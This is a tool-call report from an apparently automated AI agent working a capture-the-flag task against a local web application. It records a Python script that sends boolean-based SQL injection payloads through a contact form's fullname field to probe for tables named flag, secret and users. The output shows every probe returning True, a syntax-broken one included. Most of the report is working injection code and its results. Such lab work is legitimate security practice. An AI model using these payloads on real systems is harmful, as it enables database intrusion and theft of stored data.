# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3MrWNDxQTe8ukJrPUec8g3QIV2Z
- **Identifier**: bool_table_probe

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: 0,1
accepted_exit_codes: ""
command: |-
    python3 - <<'PY'
    import http.client, urllib.parse

    def post(fields):
        body=urllib.parse.urlencode(fields)
        c=http.client.HTTPConnection('127.0.0.1',32867,timeout=20)
        c.request('POST','/send.php',body,{'Content-Type':'application/x-www-form-urlencoded'})
        r=c.getresponse(); b=r.read().decode(errors='replace'); c.close()
        return ('Contact sent successfully' in b)

    base={'email':'a@b.com','fullname':'test','phone':'123','subject':'t'}
    # flag 表常见名字的布尔探测（基于 INSERT 布尔通道）
    for tbl in ['flag','flags','secret','secrets','users','contacts','messages']:
        p="test' and (SELECT 1 FROM %s LIMIT 1)=(SELECT 1)-- " % tbl
        print(tbl, post({**base,'fullname':p}))
    # 是否报错时与成功有不同：故意语法错误
    print('syntax-broken', post({**base,'fullname':"test' AND ((("}))
    print('base', post(base))
    PY
runtime_id: 453e0514-7e06-4731-9707-586e49ca945b
shell: ""
timeout: 60
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0,
    1
  ],
  "duration_ms": 92,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 60 seconds timeout
[info] Stdout(stream):
flag True
flags True
secret True
secrets True
users True
contacts True
messages True
syntax-broken True
base True

[info] Process observation complete in 92ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1491_session_20261204_453e0/task_react-http12700132867get_flag_from_s-3MrTwpR2/tool_calls/61_bash_bool_table_probe/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1491_session_20261204_453e0/task_react-http12700132867get_flag_from_s-3MrTwpR2/tool_calls/61_bash_bool_table_probe/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1491_session_20261204_453e0/task_react-http12700132867get_flag_from_s-3MrTwpR2/tool_calls/61_bash_bool_table_probe/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1491_session_20261204_453e0/task_react-http12700132867get_flag_from_s-3MrTwpR2/tool_calls/61_bash_bool_table_probe/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1491_session_20261204_453e0/task_react-http12700132867get_flag_from_s-3MrTwpR2/tool_calls/61_bash_bool_table_probe/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1491_session_20261204_453e0/task_react-http12700132867get_flag_from_s-3MrTwpR2/tool_calls/61_bash_bool_table_probe/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1491_session_20261204_453e0/task_react-http12700132867get_flag_from_s-3MrTwpR2/tool_calls/61_bash_bool_table_probe/manifest.json)
